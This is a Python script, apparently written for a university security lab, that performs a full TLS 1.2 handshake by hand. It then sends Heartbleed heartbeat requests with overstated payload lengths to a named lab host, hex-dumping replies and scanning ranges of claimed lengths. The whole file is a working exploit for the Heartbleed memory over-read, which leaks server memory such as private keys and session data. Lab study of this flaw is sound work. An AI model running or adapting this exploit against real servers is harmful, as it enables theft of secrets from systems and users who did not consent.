#!/usr/bin/env python3
"""Heartbleed lab probe v2: send an exact heartbeat message, dump response."""
import socket, struct, sys, os, hashlib, hmac
from cryptography import x509
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

HOST = "cns-test.idlab.uantwerpen.be"
PORT = 50021
SNI = "legacy.cns.local"
VER = b"\x03\x03"

def u16(n): return struct.pack(">H", n)
def u24(n): return struct.pack(">I", n)[1:]
def P(secret, seed, n):
    out, A = b"", seed
    while len(out) < n:
        A = hmac.new(secret, A, hashlib.sha256).digest()
        out += hmac.new(secret, A + seed, hashlib.sha256).digest()
    return out[:n]
def prf(secret, label, seed, n): return P(secret, label + seed, n)

def client_hello(cr):
    sni = SNI.encode()
    name = b"\x00" + u16(len(sni)) + sni
    ext = (b"\x00\x00" + u16(len(name)+2) + u16(len(name)) + name +
           b"\x00\x0d" + u16(18) + u16(16) + bytes.fromhex("04010501060104030503060302010203") +
           b"\x00\x0f\x00\x01\x01")
    ciphers = bytes.fromhex("009c00ff")
    body = VER + cr + b"\x00" + u16(len(ciphers)) + ciphers + b"\x01\x00" + u16(len(ext)) + ext
    return b"\x01" + u24(len(body)) + body

def seal(key, fixed, seq, ctype, pt):
    ex = struct.pack(">Q", seq)
    return ex + AESGCM(key).encrypt(fixed+ex, pt, ex+bytes([ctype])+VER+u16(len(pt)))
def opn(key, fixed, seq, ctype, payload):
    ex, ct = payload[:8], payload[8:]
    return AESGCM(key).decrypt(fixed+ex, ct, struct.pack(">Q",seq)+bytes([ctype])+VER+u16(len(ct)-16))

def recv_record(s):
    hdr = b""
    while len(hdr) < 5:
        c = s.recv(5-len(hdr))
        if not c: return None, None
        hdr += c
    n = int.from_bytes(hdr[3:5], "big"); d = b""
    while len(d) < n:
        c = s.recv(n-len(d))
        if not c: break
        d += c
    return hdr[0], d

def handshake():
    s = socket.create_connection((HOST, PORT), timeout=10); s.settimeout(10)
    cr = os.urandom(32); ch = client_hello(cr)
    s.sendall(b"\x16\x03\x01" + u16(len(ch)) + ch); tr = ch
    sr = cert = None; buf = b""; done = False
    while not done:
        t, d = recv_record(s)
        if t != 22:
            if t is None or t == 21: raise RuntimeError("handshake failed")
            continue
        buf += d
        while len(buf) >= 4:
            ml = int.from_bytes(buf[1:4], "big")
            if len(buf) < 4+ml: break
            m = buf[:4+ml]; buf = buf[4+ml:]; tr += m
            if m[0]==2: sr = m[6:38]
            if m[0]==11: cl=int.from_bytes(m[7:10],"big"); cert=m[10:10+cl]
            if m[0]==14: done = True
    pub = x509.load_der_x509_certificate(cert).public_key()
    pm = b"\x03\x03" + os.urandom(46)
    enc = pub.encrypt(pm, padding.PKCS1v15())
    cke = b"\x10" + u24(len(enc)+2) + u16(len(enc)) + enc
    s.sendall(b"\x16\x03\x03" + u16(len(cke)) + cke); tr += cke
    master = prf(pm, b"master secret", cr+sr, 48)
    kb = prf(master, b"key expansion", sr+cr, 40)
    cwk, swk, cfi, sfi = kb[:16], kb[16:32], kb[32:36], kb[36:40]
    s.sendall(b"\x14\x03\x03\x00\x01\x01")
    fin = b"\x14" + u24(12) + prf(master, b"client finished", hashlib.sha256(tr).digest(), 12)
    rec = seal(cwk, cfi, 0, 22, fin)
    s.sendall(b"\x16\x03\x03" + u16(len(rec)) + rec)
    while True:
        t, d = recv_record(s)
        if t == 20: continue
        if t == 22: break
        raise RuntimeError("no server Finished")
    return s, cwk, swk, cfi, sfi

def raw(hbmsg):
    s, cwk, swk, cfi, sfi = handshake()
    rec = seal(cwk, cfi, 1, 24, hbmsg)
    s.sendall(b"\x18\x03\x03" + u16(len(rec)) + rec)
    t, d = recv_record(s)
    s.close()
    if t == 24:
        return "heartbeat", opn(swk, sfi, 1, 24, d)
    if t == 21: return "alert", d
    if t is None: return "closed", b""
    return f"type{t}", d

def hx(b, n=400):
    out = []
    for i in range(0, min(len(b), n), 16):
        c = b[i:i+16]
        out.append("  %04x  " % i + " ".join("%02x" % x for x in c).ljust(47) +
                   "  " + "".join(chr(x) if 32 <= x < 127 else '.' for x in c))
    return "\n".join(out)

def show(label, hbmsg):
    try:
        r, pt = raw(hbmsg)
        n = len(pt) if isinstance(pt, bytes) else -1
        print(f"--- {label}: reqlen={len(hbmsg)} -> {r} resplen={n}")
        if isinstance(pt, bytes):
            print(hx(pt))
    except Exception as e:
        print(f"--- {label}: ERR {type(e).__name__} {e}")

if __name__ == "__main__":
    import sys
    mode = sys.argv[1] if len(sys.argv) > 1 else "std"
    if mode == "std":
        # classic: type,len(claimed),payload,16 pad ; payload filled with 'A'
        claimed = int(sys.argv[2], 0)
        actual = int(sys.argv[3], 0)
        pad = int(sys.argv[4], 0) if len(sys.argv) > 4 else 16
        fill = sys.argv[5].encode() if len(sys.argv) > 5 else b"A"
        payload = (fill * actual)[:actual]
        hb = b"\x01" + u16(claimed) + payload + b"\x00" * pad
        show(f"claimed={claimed:#x} actual={actual} pad={pad}", hb)
    elif mode == "claimedonly":
        claimed = int(sys.argv[2], 0)
        show(f"claimed={claimed:#x}", b"\x01" + u16(claimed) + b"A" + b"\x00" * 16)
    elif mode == "scan":
        import time
        lo, hi = int(sys.argv[2],0), int(sys.argv[3],0)
        for c in range(lo, hi+1):
            try:
                r, pt = raw(b"\x01" + u16(c) + b"A" + b"\x00"*16)
                print(f"claimed={c:#06x} {r} len={len(pt) if isinstance(pt,bytes) else -1}")
            except Exception as e:
                print(f"claimed={c:#06x} ERR {type(e).__name__}")
